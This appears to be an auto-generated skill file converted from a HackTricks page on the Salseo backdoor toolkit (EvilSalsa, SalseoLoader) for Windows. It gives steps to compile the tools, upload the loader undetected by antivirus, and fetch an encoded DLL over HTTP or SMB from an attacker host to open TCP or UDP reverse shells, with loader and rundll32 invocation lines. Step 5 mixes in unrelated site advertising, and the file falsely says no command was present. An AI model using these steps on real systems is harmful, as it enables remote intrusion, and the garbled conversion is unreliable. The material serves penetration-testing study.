---
id: challenge-salseo-d31899
name: Salseo
description: Download the source code from the github and compile EvilSalsa and SalseoLoader. You will need Visual Studio installed to compile the code. Compile those projects for the architecture of the windows box where your are going to use them(If the Windows supports x64 compile them for that architectures). You can select the architecture inside Visual Studio in the left "Build" Tab in "Platform Target". (\*\*If you can't find this options press in "Project Tab" and then in "\ Properties") Then, build both projects (Build -> Build Solution) (Inside the logs will appear the path of the executable):
category: misc
triggers: [salseo, general, unknown]
tools: [netcat, python, file]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-ba98b9ac9f31
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# Salseo

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-ba98b9ac9f31.json` (`TECH-C5AB1EABCD844815`)
**Source validation:** `imported`

## When to use

- Salseo
- general
- Unknown

## Steps

### 1. Windows

Ok, now you have everything you need to execute all the Salseo thing: the encoded EvilDalsa.dll and the binary of SalseoLoader. Upload the SalseoLoader.exe binary to the machine. They shouldn't be detected by any AV... Documented artifact: EncrypterAssembly.exe EncrypterAssembly.exe EvilSalsax.dll password evilsalsa.dll.txt

### 2. **Getting a TCP reverse shell (downloading encoded dll through HTTP)**

Remember to start a nc as the reverse shell listener and a HTTP server to serve the encoded evilsalsa. Documented artifact: SalseoLoader.exe password http:///evilsalsa.dll.txt reversetcp

### 3. **Getting a UDP reverse shell (downloading encoded dll through SMB)**

Remember to start a nc as the reverse shell listener, and a SMB server to serve the encoded evilsalsa (impacket-smbserver). Documented artifact: SalseoLoader.exe password \\/folder/evilsalsa.dll.txt reverseudp

### 4. Test the generated Dll

Copy and paste the Dll where you want to test it. Execute: If no error appears, probably you have a functional DLL!!

**Expected:** rundll32.exe SalseoLoader.dll,main

### 5. CMD

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @hacktricks\_live. Share your hacking tricks by submitting PRs to the HackTricks and HackTric Documented artifact: set pass=password set payload=http://{target_ip}/evilsalsax64.dll.txt set lhost={target_ip} set lport=1337 set shell=reversetcp rundll32.exe SalseoLoader.dll,main

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
